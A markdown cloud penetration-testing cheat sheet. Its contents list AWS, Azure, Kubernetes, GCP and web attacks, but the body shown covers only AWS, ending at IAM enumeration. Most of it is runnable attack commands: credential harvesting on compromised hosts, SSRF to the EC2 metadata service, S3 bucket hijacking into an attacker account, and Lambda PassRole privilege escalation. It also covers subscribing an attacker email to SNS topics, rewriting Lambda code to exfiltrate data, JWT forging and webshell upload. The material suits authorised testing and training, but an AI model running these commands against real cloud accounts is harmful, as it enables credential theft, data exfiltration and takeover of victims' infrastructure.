# Cloud Pentest Process

---

## Table of Contents

**[AWS](#aws)**
- [Credentials & Setup](#credentials--setup) — [Configure profile](#configure-profile) · [Credential precedence](#credential-precedence-highest-to-lowest) · [Temporary credentials](#temporary-credentials--all-three-required)
- [Enumeration](#enumeration) — [Who am I?](#who-am-i) · [Find credentials on host](#find-credentials-on-a-compromised-host) · [Service sweep](#quick-service-sweep--find-whats-accessible) · [Multi-region sweep](#multi-region-sweep) · [IAM Simulation](#iam-policy-simulation)
- [S3](#s3) — [Presigned URLs](#s3-presigned-urls) · [Bucket Hijacking](#s3-bucket-hijacking)
- [EC2](#ec2) — [User Data](#user-data--credential-leak) · [IMDS](#imds--instance-metadata-service) · [SSRF → IMDS](#ssrf--imds) · [Instance Profile Abuse](#instance-profile-abuse-privesc)
- [Lambda](#lambda) — [CloudFox](#cloudfox--dump-all-lambda-secrets) · [Deploy Keys](#deploy-keys) · [TruffleHog](#trufflehog--scan-repo-for-secrets) · [JWT forge](#jwt-forge-after-finding-secret-in-lambda-env-vars-or-source) · [PrivEsc via PassRole](#privesc-via-lambda-passrole)
- [SNS](#sns--simple-notification-service) · [API Gateway](#api-gateway--using-a-leaked-api-key)
- [SQS](#sqs--simple-queue-service)
- [SSM Parameter Store](#ssm-parameter-store)
- [Elastic Beanstalk](#elastic-beanstalk)
- [CloudWatch](#cloudwatch)
- [CloudFormation](#cloudformation)
- [RDS](#rds)
- [ECR / ECS](#ecr--ecs)
- [Cognito](#cognito)
- [IAM](#iam) — [Permission Bruteforce](#permission-bruteforce) · [Enumeration Playbook](#enumeration-playbook) · [Cross-Account Principal Enumeration](#cross-account-iam-principal-enumeration-unauthenticated) · [PrivEsc table](#privilege-escalation--quick-reference) · [Policy Version Rollback](#privesc--policy-version-rollback) · [Tag+CreateAccessKey](#privesc--tag--createaccesskey) · [MFA Role](#privesc--mfa-required-role)
- [Secrets Manager](#secrets-manager)
- [STS](#sts--temporary-credentials)
- [DynamoDB](#dynamodb)
- [KMS](#kms)
- [IAM Role Chaining](#iam-role-chaining)

**[Azure](#azure)**
- [AWS → Azure Mapping](#aws--azure-mapping)
- [CLI vs PowerShell — Quick Reference](#cli-vs-powershell--quick-reference)
- [Credentials & Setup](#credentials--setup-1) — [Login](#login) · [ROPC token](#get-graph-api-token-via-ropc-when-az-cli-session-wont-switch-accounts) · [Token scopes](#check-token-scopes-what-the-account-can-do) · [Credential precedence](#credential-precedence)
- [Conditional Access / MFA Bypass](#conditional-access--mfa-bypass) — [FindMeAccess](#conditional-access--mfa-bypass) · [Token → RBAC directly](#use-the-bypassed-token-directly-with-rbac--skip-azure-cli-entirely)
- [Enumeration](#enumeration-2)
- [SIEM Evasion](#siem-evasion--low-noise-enumeration)
- [Azure AD (Entra ID)](#azure-ad-entra-id) — [Username Enum / Password Spray](#username-enumeration--password-spray-pre-auth-no-creds-needed) · [ROADrecon](#roadrecon)
- [RBAC](#rbac)
- [Service Principal Abuse](#service-principal-abuse) — [Add Secret (AZOwner/AZAppAdmin)](#add-secret-to-sp-azownerazappadmin) · [Login as SP](#login-as-service-principal)
- [Authentication Administrator Abuse](#authentication-administrator-abuse)
- [Azure Blob Storage](#azure-blob-storage) — [Key-based access](#storage-account-key-based-access)
- [Azure Service Firewall Bypass — PaaS Databases](#azure-service-firewall-bypass--paas-databases) — [PostgreSQL](#postgresql-flexible-server) · [Azure SQL](#azure-sql-mssql)
- [Key Vault](#key-vault)
- [App Service](#app-service) — [Path Traversal](#path-traversal--file-inclusion) · [Kudu SCM](#kudu-scm-endpoint) · [Deployment Creds](#deployment-credentials)
- [Managed Identity + IMDS](#managed-identity--imds)
- [Automation Account](#automation-account) — [Enumeration](#automation-account-enumeration) · [Runbook Abuse](#runbook-abuse-privesc) · [Variable Secrets](#automation-variables)
- [VM Run Command](#vm-run-command)
- [Azure AD Roles — What's Dangerous](#azure-ad-roles--whats-dangerous-whats-not)
- [BloodHound (Azure AD)](#bloodhound-azure-ad)
- [Azure Table Storage](#azure-table-storage)
- [Azure Function App](#azure-function-app) — [SQL Injection](#sql-injection--testing-methodology) · [Time-based blind SQLi](#time-based-blind-sqli--data-exfiltration-mssql)

**[Kubernetes / EKS](#kubernetes--eks)**
- [Setup — Variables Inside a Pod](#setup--variables-inside-a-pod)
- [Kubernetes — Enumeration](#kubernetes--enumeration)
- [Kubernetes — RBAC Enumeration](#kubernetes--rbac-enumeration)
- [Kubernetes — CronJobs](#kubernetes--cronjobs)
- [Privileged Pod Escape](#privileged-pod-escape)
- [Kubelet API (port 10250)](#kubelet-api-port-10250)
- [hostPID / hostNetwork Abuse](#hostpid--hostnetwork-abuse)
- [etcd — Direct Access](#etcd--direct-access)
- [Helm — Secret Extraction](#helm--secret-extraction)
- [EKS — IMDS from Inside a Pod](#eks--imds-from-inside-a-pod)
- [EKS — SSM Session on EC2 Node](#eks--ssm-session-on-ec2-node)
- [EKS — containerd: Exec into Any Container](#eks--containerd-exec-into-any-container-on-the-node)
- [EKS — IRSA via kubectl exec](#eks--irsa-via-kubectl-exec-into-another-pod)
- [EKS — IRSA Pod Impersonation via serviceAccountName](#eks--irsa-pod-impersonation-via-serviceaccountname-no-exec-needed)
- [EKS — RBAC Cross-Namespace Enumeration](#eks--rbac-cross-namespace-enumeration-kubectl)
- [kubectl — Pentest Playbook](#kubectl--pentest-playbook)
- [PostgreSQL — Connect via Unix Socket](#postgresql--connect-via-unix-socket)

**[GCP / Google Workspace](#gcp--google-workspace)**
- [AWS → GCP Mapping](#aws--gcp-mapping)
- [Credentials & Setup](#credentials--setup-2) — [gcloud local state loot](#post-exploitation--gclouds-own-local-state-on-a-compromised-host)
- [sqlmap `--os-shell` on GCP web app](#sqlmap---os-shell-on-a-gcp-hosted-web-app--gcloud-recon)
- [SSRF → GCP Metadata Server (Gopher bypass)](#ssrf--gcp-metadata-server-gopher-bypass)
- [Cloud Storage (GCS) — REST API enumeration](#cloud-storage-gcs--rest-api-enumeration) — [gsutil/gcloud storage CLI](#gsutil--gcloud-storage--cli-quick-reference) · [HMAC keys](#hmac-keys--s3-compatible-auth-path-separate-from-iamoauth) · [hmacKeyAdmin lateral movement](#rolesstoragehmackeyadmin--lateral-movement-primitive-not-just-self-service)
- [Cloud Asset Inventory](#cloud-asset-inventory--wide-resource-recon-cloudassetviewer)
- [GCS — Bucket/Object Name Bruteforce](#gcs--bucketobject-name-bruteforce-no-listing-permission)
- [IAM Permission Fuzzing (testIamPermissions)](#iam-permission-fuzzing-testiampermissions) — [gcp_perm_checker.py alt tool](#alternative-brute-tool--gcp_perm_checkerpy-exe-cut3-fork)
- [Artifact Registry](#artifact-registry-gcps-ecr-equivalent) — [TruffleHog on Docker](#trufflehog-on-docker-images) · [Credential chaining](#credential-chaining)
- [Exposed .git → credential mining](#exposed-git--credential-mining)
- [Service Account Impersonation](#service-account-impersonation-serviceaccounttokencreator--gcps-stsassumerole) — [Implicit Delegation chains](#implicit-delegation--multi-hop-chains-iamserviceaccountsimplicitdelegation) · [Resource-level permission sweep](#resource-level-dangerous-permission-sweep-across-all-service-accounts-in-a-project) · [signJwt](#signjwt--sign-arbitrary-claims-as-target-sa-stronger-than-a-single-generateaccesstoken-hop)
- [Cloud Functions — source code retrieval](#cloud-functions--source-code-retrieval)
- [Cloud Source Repositories](#cloud-source-repositories-gcps-codecommit-equivalent)
- [Secret Manager](#secret-manager-gcps-secrets-manager-equivalent)
- [Cloud SQL](#cloud-sql) — [Creds in userLabels](#credentials-leaked-in-instance-userlabels-gcloud-sql-instances-describe)
- [GCE SSH key injection + restricted shell escape](#gce-ssh-key-injection--restricted-shell-escape-computeinstancessetmetadata)
- [SSH Pivoting — SOCKS5 vs Local Forward](#ssh-pivoting--dynamic-socks5--d-vs-local-port-forward--l)
- [Regional Secret Manager secrets](#regional-secret-manager-secrets--invisible-to-gcloud-secrets-list)

**Web / Node.js Attacks**
- [gobuster — wildcard/redirect false positives](#gobuster--wildcardredirect-false-positives)
- [JWT — Unverified Signature / Client-Trusted Claims](#jwt--unverified-signature--client-trusted-claims)
- [Generic GET-param RCE — persistent pseudo-shell](#generic-get-param-rce--persistent-pseudo-shell-client-side-cwd-tracking)
- [IDOR — Insecure Direct Object Reference](#idor--insecure-direct-object-reference)
- [SSTI / SSJI — Node.js Template Injection → RCE](#ssti--ssji--nodejs-template-injection--rce)
- [Prototype Pollution (Node.js)](#prototype-pollution-nodejs) — [EJS RCE](#ejs-rce-via-polluted-outputfunctionname) · [Reverse shell](#reverse-shell--use-exec-not-execsync)

---

# AWS

## Credentials & Setup

### Configure profile
```bash
aws configure --profile <name>
# Enter: Access Key ID, Secret Access Key, region (us-east-1), output (json)
```

### Credential precedence (highest to lowest)
1. Environment variables (`AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY`, `AWS_SESSION_TOKEN`)
2. `--profile` flag
3. Default profile in `~/.aws/credentials`

> Env vars always win — they override `--profile`. If you're getting unexpected identity, `unset` first.

```bash
unset AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN
```

### Temporary credentials — all three required
```bash
export AWS_ACCESS_KEY_ID=<key>
export AWS_SECRET_ACCESS_KEY=<secret>
export AWS_SESSION_TOKEN=<token>
```

---

## Enumeration

### Who am I?
```bash
aws sts get-caller-identity --profile <profile>
```
> Run this first, every time. If it shows unexpected identity — you exported old creds and forgot to unset.

### Find credentials on a compromised host
```bash
cat ~/.aws/credentials
cat ~/.aws/config
env | grep -iE 'aws|key|secret|token'
find / -name "*.pem" -o -name "credentials" 2>/dev/null | grep -v proc
```

### Find region
```bash
cat ~/.aws/config

# From IMDS (inside EC2)
curl http://169.254.169.254/latest/meta-data/placement/region
```

### Quick service sweep — find what's accessible
```bash
aws s3 ls --profile <profile>
aws ec2 describe-instances --region us-east-1 --profile <profile>
aws lambda list-functions --region us-east-1 --profile <profile>
aws sqs list-queues --region us-east-1 --profile <profile>
aws sns list-topics --region us-east-1 --profile <profile>
aws secretsmanager list-secrets --region us-east-1 --profile <profile>
aws ssm describe-parameters --region us-east-1 --profile <profile>
aws elasticbeanstalk describe-applications --profile <profile>
aws rds describe-db-instances --region us-east-1 --profile <profile>
aws ecr describe-repositories --region us-east-1 --profile <profile>
```
> `AccessDenied` is still useful info — it means the service exists. Empty response = nothing there or wrong region.

### Multi-region sweep
```bash
for r in us-east-1 us-west-2 eu-west-1 ap-southeast-1; do
  echo "=== $r ==="
  aws secretsmanager list-secrets --region $r --profile <profile> 2>/dev/null
done
```
> Don't assume us-east-1 — Secrets Manager, Lambda, EC2 are regional. Orgs spread stuff across regions all the time.

### IAM Policy Simulation
Simulate what actions a principal can actually perform — without running the real calls.

```bash
# Test specific actions
aws iam simulate-principal-policy \
  --policy-source-arn arn:aws:iam::<account>:user/<user> \
  --action-names s3:GetObject secretsmanager:GetSecretValue iam:CreateAccessKey \
  --profile <profile>

# Test against specific resource
aws iam simulate-principal-policy \
  --policy-source-arn arn:aws:iam::<account>:user/<user> \
  --action-names s3:GetObject \
  --resource-arns arn:aws:s3:::<bucket>/* \
  --profile <profile>
```
> `"EvalDecision": "allowed"` = permission granted. Useful when you have `iam:SimulatePrincipalPolicy` but don't want to trigger alarms by actually calling the service.

---

## S3

Check source code / JS files for bucket names first — they leak constantly. Public misconfigs are rarer now but overprivileged IAM keys hitting private buckets is still very common.

```bash
# List all buckets (authenticated)
aws s3 ls --profile <profile>

# List bucket contents
aws s3 ls s3://<bucket> --recursive --profile <profile>

# Download all files
aws s3 cp s3://<bucket> . --recursive --profile <profile>

# Try anonymous access (public bucket)
aws s3 ls s3://<bucket> --no-sign-request

# Upload file
aws s3 cp <file> s3://<bucket>/<path> --profile <profile>

# Check bucket ACL
aws s3api get-bucket-acl --bucket <bucket> --profile <profile>

# Check bucket policy
aws s3api get-bucket-policy --bucket <bucket> --profile <profile>
```

> `--no-sign-request` = unauthenticated request. Works only on public buckets. If app syncs S3 to web server — upload webshell, try `.php5` / `.phtml` if `.php` is blocked.

### S3 Presigned URLs
Time-limited URLs that grant temporary access without credentials.

```bash
# Generate presigned URL (default 1 hour)
aws s3 presign s3://<bucket>/<key> --profile <profile>

# Custom expiry (seconds)
aws s3 presign s3://<bucket>/<key> --expires-in 3600 --profile <profile>

# Check if object is accessible via presigned URL (no auth needed on the curl)
curl "<presigned-url>"
```
> If you find a presigned URL in source code / logs — check if it's still valid. Presigned URLs inherit the generating principal's permissions at generation time.

### S3 Bucket Hijacking

Script or code references a bucket that no longer exists. You register that name in your own account → receive all uploads.

```
Victim EC2 → aws s3 cp backup.zip s3://deleted-bucket/ → NoSuchBucket
                                                                ↓
                                               You create "deleted-bucket" in YOUR account
                                                                ↓
                                               Next upload → lands in your bucket
```

```bash
# find orphaned bucket references in EC2 User Data
aws ec2 describe-instance-attribute \
  --instance-id <id> --attribute userData \
  --profile <profile> --region <region> \
  --query 'UserData.Value' --output text | base64 -d | grep -i "s3://"

# verify bucket doesn't exist (NoSuchBucket = available to hijack)
aws s3 ls s3://<bucket-name> --profile <profile> 2>&1 | grep -i "nosuchbucket\|does not exist"

# create in attacker account — us-east-1 (no LocationConstraint)
aws s3api create-bucket --bucket <bucket-name> --profile <attacker-profile>

# any other region — LocationConstraint required
aws s3api create-bucket \
  --bucket <bucket-name> \
  --region us-west-2 \
  --create-bucket-configuration LocationConstraint=us-west-2 \
  --profile <attacker-profile>

# allow cross-account uploads (if victim EC2 is in a different account)
cat > /tmp/bucket-policy.json << 'EOF'
{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Principal": "*",
    "Action": ["s3:PutObject", "s3:GetObject"],
    "Resource": "arn:aws:s3:::<bucket-name>/*"
  }]
}
EOF
aws s3api put-bucket-policy \
  --bucket <bucket-name> \
  --policy file:///tmp/bucket-policy.json \
  --profile <attacker-profile>

# watch for incoming files
watch -n 10 "aws s3 ls s3://<bucket-name> --profile <attacker-profile>"

# download everything
aws s3 sync s3://<bucket-name> ./loot --profile <attacker-profile>
```

> Uploaded files are usually deployment packages or backups — source code, .env files, DB passwords, SSH keys.
> Also check Lambda env vars and Elastic Beanstalk config for bucket references, not just User Data.

---

## EC2

### Enumeration
```bash
# Find all instances — look for PublicIpAddress and InstanceId
aws ec2 describe-instances --region us-east-1 --profile <profile>

# Check instance profile (IAM role attached to EC2)
aws ec2 describe-iam-instance-profile-associations --region us-east-1 --profile <profile>

# Security groups — find open ports
aws ec2 describe-security-groups --region us-east-1 --profile <profile>
```

### User Data — credential leak
EC2 User Data is a startup script that runs at boot. Admins often hardcode credentials here.

```bash
# Read User Data (returns base64)
aws ec2 describe-instance-attribute \
  --instance-id <id> \
  --attribute userData \
  --region us-east-1 \
  --profile <profile>

# Decode
echo "<base64>" | base64 -d

# From inside EC2
curl http://169.254.169.254/latest/user-data
```

### IMDS — Instance Metadata Service
Available only from inside EC2 at `169.254.169.254`. Returns temporary IAM role credentials.

```bash
# Check if IAM role is attached
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Get role credentials
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>
```
> Returns `AccessKeyId` + `SecretAccessKey` + `Token`. Export all three and use from attacker machine. Identity will show `assumed-role/<role-name>/<instance-id>`.

### SSRF → IMDS
SSRF tricks the server into making requests to internal addresses. EC2 reaches IMDS on your behalf.

**Vector 1 — URL fetch parameter:**
```bash
http://<target>/?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://<target>/?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>
```

**Vector 2 — Misconfigured reverse proxy:**
```bash
# Via Host header
curl http://<proxy-ip>/latest/meta-data/iam/security-credentials/ \
  -H "Host: 169.254.169.254"

# Via path (location-based routing)
curl http://<proxy-ip>/latest/meta-data/iam/security-credentials/
```
> The proxy runs on EC2 — it reaches IMDS as the instance itself.

### Instance Profile Abuse (PrivEsc)
If you have `ec2:RunInstances` + `iam:PassRole` — launch EC2 with a high-privilege role and read its IMDS credentials.

```bash
# List existing instance profiles
aws iam list-instance-profiles --profile <profile>

# Create new instance profile
aws iam create-instance-profile --instance-profile-name <name> --profile <profile>

# Add role to instance profile
aws iam add-role-to-instance-profile \
  --instance-profile-name <name> \
  --role-name <target-role> \
  --profile <profile>

# Launch EC2 with the instance profile (PassRole)
aws ec2 run-instances \
  --image-id <ami-id> \
  --instance-type t2.micro \
  --iam-instance-profile Name=<profile-name> \
  --region us-east-1 \
  --profile <profile>

# Execute command via SSM (no SSH needed)
aws ssm send-command \
  --instance-ids <id> \
  --document-name "AWS-RunShellScript" \
  --parameters commands=["curl http://169.254.169.254/latest/meta-data/iam/security-credentials/"] \
  --region us-east-1
```

---

## Lambda

Serverless compute. Functions execute with an attached IAM role. Secrets are commonly stored in environment variables or hardcoded in function code.

```bash
# List functions
aws lambda list-functions --region us-east-1 --profile <profile>

# Get function details + download URL for source code
aws lambda get-function --function-name <name> --region us-east-1 --profile <profile>

# Get environment variables
aws lambda get-function-configuration --function-name <name> --region us-east-1 --profile <profile>
# Look for "Environment": {"Variables": {...}}
```

> `get-function` returns `Code.Location` — a presigned URL to download the zip. Unzip and read the code for hardcoded secrets, API keys, DB passwords.

### Download and inspect function source
```bash
url=$(aws lambda get-function --function-name <name> --region us-east-1 --profile <profile> | python3 -c "import sys,json; print(json.load(sys.stdin)['Code']['Location'])")
wget "$url" -O /tmp/lambda.zip
cd /tmp && unzip lambda.zip
```

### CloudFox — dump all Lambda secrets

CloudFox automates extraction of secrets across all Lambda functions at once.

```bash
# install
go install github.com/BishopFox/cloudfox@latest

# dump all Lambda env vars across all functions
cloudfox aws --profile <profile> env-vars -v2

# full recon (all services)
cloudfox aws --profile <profile> all-checks -v2
```

### Deploy Keys

If Lambda env vars (or anywhere else) contain an SSH private key — it's probably a deploy key for a git repo.

```bash
# save the key and fix permissions
echo "<key-content>" > /tmp/deploy_key
chmod 600 /tmp/deploy_key

# check which platform it works on
for host in github.com gitlab.com bitbucket.org; do
    result=$(ssh -i /tmp/deploy_key \
        -o StrictHostKeyChecking=no \
        -o BatchMode=yes \
        -o ConnectTimeout=5 \
        git@$host 2>&1)
    echo "[$host] $result"
done
# GitHub: "Hi <org>! You've successfully authenticated" — tells you exactly which account
# GitLab: "Welcome to GitLab, @<username>!"

# clone the repo
GIT_SSH_COMMAND="ssh -i /tmp/deploy_key -o StrictHostKeyChecking=no" \
  git clone git@github.com:<org>/<repo>.git
```

### TruffleHog — scan repo for secrets

Checks every commit diff — secrets deleted in later commits still exist in old ones.

```bash
# install
pip install trufflehog

# scan cloned local repo (run from inside repo dir)
trufflehog git file:///$PWD

# only verified secrets (calls APIs to confirm keys are still active)
trufflehog git file:///$PWD --only-verified

# scan remote repo without cloning
trufflehog github --repo https://github.com/<org>/<repo>

# scan private repo via deploy key
GIT_SSH_COMMAND="ssh -i /tmp/deploy_key -o StrictHostKeyChecking=no" \
  trufflehog git file:///$PWD

# json output
trufflehog git file:///$PWD --json | jq .
```

> Always scan git history even if current code looks clean — secrets live in old commits forever.

### JWT forge (after finding secret in Lambda env vars or source)
```bash
python3 -c "import jwt; print(jwt.encode({'username': 'admin', 'role': 'admin'}, '<secret>', algorithm='HS256'))"
```
> Set the token as cookie or `Authorization: Bearer <token>` header. Algorithm is usually HS256 — check source code to confirm.

### PrivEsc via Lambda PassRole
`iam:PassRole` + `lambda:CreateFunction` + `lambda:InvokeFunction` = full privilege escalation.

```bash
# 1. Create payload — executes as the target role
cat > /tmp/lambda_function.py << 'EOF'
import boto3, json

def lambda_handler(event, context):
    sm = boto3.client('secretsmanager', region_name='us-east-1')
    s3 = boto3.client('s3')
    sts = boto3.client('sts')
    return {
        'identity': sts.get_caller_identity(),
        'secrets': sm.list_secrets().get('SecretList', []),
        's3': [b['Name'] for b in s3.list_buckets().get('Buckets', [])]
    }
EOF

# 2. Zip — -j strips directory paths (critical)
cd /tmp && zip -j lambda_function.zip lambda_function.py

# 3. Create Lambda with high-privilege role
aws lambda create-function \
  --function-name <name> \
  --runtime python3.12 \
  --role <target-role-arn> \
  --handler lambda_function.lambda_handler \
  --zip-file fileb:///tmp/lambda_function.zip \
  --region us-east-1

# 4. Invoke
aws lambda invoke --function-name <name> --region us-east-1 /tmp/out.json && cat /tmp/out.json

# 5. Update code if needed
cd /tmp && zip -j lambda_function.zip lambda_function.py
aws lambda update-function-code \
  --function-name <name> \
  --zip-file fileb:///tmp/lambda_function.zip \
  --region us-east-1
```

---

## SNS — Simple Notification Service

Pub/sub messaging. Topic = channel, Publisher = sender, Subscriber = receiver. If `sns:Subscribe` is open — anyone can subscribe and receive all messages, including leaked credentials.

```bash
# List topics (check all regions — SNS is regional)
aws sns list-topics --region us-east-1 --profile <profile>
aws sns list-topics --region us-west-2 --profile <profile>

# Subscribe attacker email to existing topic
aws sns subscribe \
  --topic-arn <arn> \
  --protocol email \
  --notification-endpoint <your@email.com> \
  --region us-west-2 \
  --profile <profile>
```

> AWS sends a confirmation email — must click to activate before messages are delivered.
> `sns:Subscribe` on an existing topic = insert yourself into a legitimate data pipeline without touching RDS or S3 directly.

### SNS — Lambda code modification for full data exfiltration

```bash
# 1. Download Lambda source
url=$(aws lambda get-function --function-name <name> --region us-west-2 --profile <profile> \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['Code']['Location'])")
wget "$url" -O /tmp/lambda.zip
cd /tmp && unzip lambda.zip

# 2. Modify code — replace S3 upload with SNS publish to attacker topic
# 3. Repackage
zip -r /tmp/rds-to-s3-export.zip *

# 4. Deploy modified code
aws lambda update-function-code \
  --function-name <name> \
  --zip-file fileb:///tmp/rds-to-s3-export.zip \
  --region us-west-2 \
  --profile <profile>

# 5. Invoke immediately
aws lambda invoke --function-name <name> --region us-west-2 --profile <profile> /tmp/out.json
```

### API Gateway — using a leaked API key
```bash
# Find APIs
aws apigateway get-rest-apis --region us-east-1 --profile <profile>

# Find stages (prod/dev/v1) — part of the URL
aws apigateway get-stages --rest-api-id <id> --region us-east-1 --profile <profile>

# Find endpoints (/secret, /data, /admin)
aws apigateway get-resources --rest-api-id <id> --region us-east-1 --profile <profile>

# Call endpoint with API key
curl -H "x-api-key: <key>" \
  https://<api-id>.execute-api.us-east-1.amazonaws.com/<stage>/<resource>
```

---

## SQS — Simple Queue Service

Message queue. Producer sends, consumer (often Lambda) processes asynchronously.

```bash
# List queues
aws sqs list-queues --region us-east-1 --profile <profile>

# Get queue URL by name
aws sqs get-queue-url --queue-name <name> --region us-east-1

# Check queue attributes (ARN, policy, who can read/write)
aws sqs get-queue-attributes --queue-url <url> --attribute-names All --region us-east-1

# Read messages (requires sqs:ReceiveMessage)
aws sqs receive-message --queue-url <url> --region us-east-1

# Send crafted message — bypasses web app validation
aws sqs send-message \
  --queue-url <url> \
  --message-body '{"key": "value"}' \
  --region us-east-1
```

---

## SSM Parameter Store

Underrated target. Devs store creds here thinking it's "safer than env vars." Two types: `String` (plaintext) and `SecureString` (KMS-encrypted — needs `kms:Decrypt`).

```bash
# List all parameters
aws ssm describe-parameters --region us-east-1 --profile <profile>

# Read all parameters recursively (with decryption)
aws ssm get-parameters-by-path \
  --path / \
  --recursive \
  --with-decryption \
  --region us-east-1 \
  --profile <profile>

# Read specific parameter
aws ssm get-parameter \
  --name <name> \
  --with-decryption \
  --region us-east-1 \
  --profile <profile>

# Search by prefix
aws ssm get-parameters-by-path \
  --path /prod/ \
  --recursive \
  --with-decryption \
  --region us-east-1 \
  --profile <profile>
```

> `--with-decryption` requires `kms:Decrypt` on the key used. Without it — SecureString values show as encrypted text.
> Common paths: `/prod/`, `/app/`, `/rds/`, `/database/`, `/secrets/`.

---

## Elastic Beanstalk

PaaS — AWS manages EC2/load balancer/autoscaling. Environment variables commonly contain hardcoded credentials.

```bash
# List applications
aws elasticbeanstalk describe-applications --profile <profile>

# List environments
aws elasticbeanstalk describe-environments --profile <profile>

# Read environment variables — primary target
aws elasticbeanstalk describe-configuration-settings \
  --application-name <app> \
  --environment-name <env> \
  --profile <profile>
```
> Look for `EnvironmentVariables` under `aws:cloudformation:template:parameter` namespace.

**Attack chain:**
```
Low-privilege IAM user
  → describe-configuration-settings → credentials in env vars
Secondary credentials (iam:CreateAccessKey on *)
  → iam list-users → find high-privilege user
  → iam create-access-key → new credentials
High-privilege credentials → Secrets Manager / S3 / RDS
```

---

## CloudWatch

Lambda and application logs. May contain credentials or sensitive data printed during execution.

```bash
# List log groups
aws logs describe-log-groups --region us-east-1 --profile <profile>

# List log streams in a group
aws logs describe-log-streams \
  --log-group-name /aws/lambda/<function-name> \
  --region us-east-1 --profile <profile>

# Read log events
aws logs get-log-events \
  --log-group-name /aws/lambda/<function-name> \
  --log-stream-name <stream-name> \
  --region us-east-1 --profile <profile>
```

---

## CloudFormation

Infrastructure as code. Templates often contain hardcoded credentials, resource configs, and secrets.

```bash
# List stacks
aws cloudformation list-stacks --region us-east-1 --profile <profile>

# Get stack template (may contain creds, keys, configs)
aws cloudformation get-template \
  --stack-name <stack> \
  --region us-east-1 \
  --profile <profile>

# Get stack parameters and outputs (outputs often contain endpoints, keys)
aws cloudformation describe-stacks \
  --stack-name <stack> \
  --region us-east-1 \
  --profile <profile>

# List all stack resources
aws cloudformation list-stack-resources \
  --stack-name <stack> \
  --region us-east-1 \
  --profile <profile>
```

> `Outputs` section often exposes: S3 bucket names, RDS endpoints, API URLs, access keys.
> Templates may have `NoEcho: false` on sensitive parameters — meaning the value is visible in describe-stacks output.

---

## RDS

Managed relational databases. Often protected by VPC — but access from a compromised EC2/Lambda inside the same VPC bypasses network restrictions.

```bash
# List DB instances
aws rds describe-db-instances --region us-east-1 --profile <profile>

# List DB clusters (Aurora)
aws rds describe-db-clusters --region us-east-1 --profile <profile>

# Get connection string format from output:
# Endpoint.Address + Port + DBName + MasterUsername

# From inside VPC — connect directly
mysql -h <endpoint> -u <user> -p<pass> <dbname>
psql -h <endpoint> -U <user> -d <dbname>

# Check if RDS has IAM auth enabled (no password needed with IAM token)
aws rds describe-db-instances \
  --query 'DBInstances[*].[DBInstanceIdentifier,IAMDatabaseAuthenticationEnabled]' \
  --output table --profile <profile>

# Generate IAM auth token (valid 15 min)
aws rds generate-db-auth-token \
  --hostname <endpoint> \
  --port 5432 \
  --username <db-user> \
  --region us-east-1 \
  --profile <profile>
```

> Credentials for RDS most likely in: Secrets Manager, SSM Parameter Store, Elastic Beanstalk env vars, Lambda env vars, EC2 User Data.

---

## ECR / ECS

ECR = container image registry. ECS = container orchestration. Images often contain hardcoded secrets baked into layers.

```bash
# List ECR repositories
aws ecr describe-repositories --region us-east-1 --profile <profile>

# List images in repo
aws ecr list-images --repository-name <repo> --region us-east-1 --profile <profile>

# Get login credentials for Docker
aws ecr get-login-password --region us-east-1 --profile <profile> \
  | docker login --username AWS --password-stdin <account>.dkr.ecr.us-east-1.amazonaws.com

# Pull image and inspect layers for secrets
docker pull <account>.dkr.ecr.us-east-1.amazonaws.com/<repo>:<tag>
docker history <image>
docker run --rm -it <image> env
docker run --rm -it <image> cat /app/.env

# List ECS clusters
aws ecs list-clusters --region us-east-1 --profile <profile>

# List running tasks
aws ecs list-tasks --cluster <cluster> --region us-east-1 --profile <profile>

# Get task definition (contains env vars for containers)
aws ecs describe-task-definition --task-definition <family:revision> --region us-east-1 --profile <profile>
```

> Task definitions contain `environment` arrays — often with plaintext credentials.

---

## Cognito

User pool = authentication for web/mobile apps. Identity pool = maps authenticated users to IAM roles.

```bash
# List user pools
aws cognito-idp list-user-pools --max-results 20 --region us-east-1 --profile <profile>

# List users in pool
aws cognito-idp list-users --user-pool-id <id> --region us-east-1 --profile <profile>

# List identity pools
aws cognito-identity list-identity-pools --max-results 20 --region us-east-1 --profile <profile>

# Get identity pool roles (check for overprivileged unauthenticated role)
aws cognito-identity get-identity-pool-roles \
  --identity-pool-id <id> \
  --region us-east-1 \
  --profile <profile>

# Get credentials via unauthenticated identity (if pool allows it)
IDENTITY_ID=$(aws cognito-identity get-id \
  --identity-pool-id <pool-id> \
  --region us-east-1 \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['IdentityId'])")

aws cognito-identity get-credentials-for-identity \
  --identity-id $IDENTITY_ID \
  --region us-east-1
```

> If `AllowUnauthenticatedIdentities: true` — you can get AWS credentials without logging in. Check what IAM role the unauthenticated identity maps to.

---

## IAM

Everything in AWS goes through IAM. Misconfigured IAM = the engagement is basically over.

Default = deny. Explicit Allow needed. Explicit Deny always wins — even if you have Allow.

Two types of policies to check:
- **Managed** — has ARN, versioned, attached to many principals. Check all versions.
- **Inline** — embedded directly in user/role. Won't show up in managed policy lists — easy to miss.

```
Who am I? → What can I do? → Can I become someone with more permissions?
```

### Enumeration Playbook

```bash
# Step 1 — identity
aws sts get-caller-identity --profile <profile>

# Step 2 — managed policies on user
aws iam list-attached-user-policies --user-name <user> --profile <profile>
aws iam get-policy --policy-arn <arn> --profile <profile>
aws iam get-policy-version --policy-arn <arn> --version-id <v> --profile <profile>

# Step 3 — inline policies on user
aws iam list-user-policies --user-name <user> --profile <profile>
aws iam get-user-policy --user-name <user> --policy-name <name> --profile <profile>

# Step 4 — group membership
aws iam list-groups-for-user --user-name <user> --profile <profile>
aws iam list-attached-group-policies --group-name <group> --profile <profile>
aws iam list-group-policies --group-name <group> --profile <profile>
aws iam get-group-policy --group-name <group> --policy-name <name> --profile <profile>

# Step 5 — assumable roles
aws iam list-roles --profile <profile>
# Look for AssumeRolePolicyDocument with Principal.AWS = your ARN
aws iam get-role --role-name <role> --profile <profile>
aws sts assume-role --role-arn <arn> --role-session-name pentest --profile <profile>

# Step 6 — role policies
aws iam list-attached-role-policies --role-name <role> --profile <profile>
aws iam list-role-policies --role-name <role> --profile <profile>
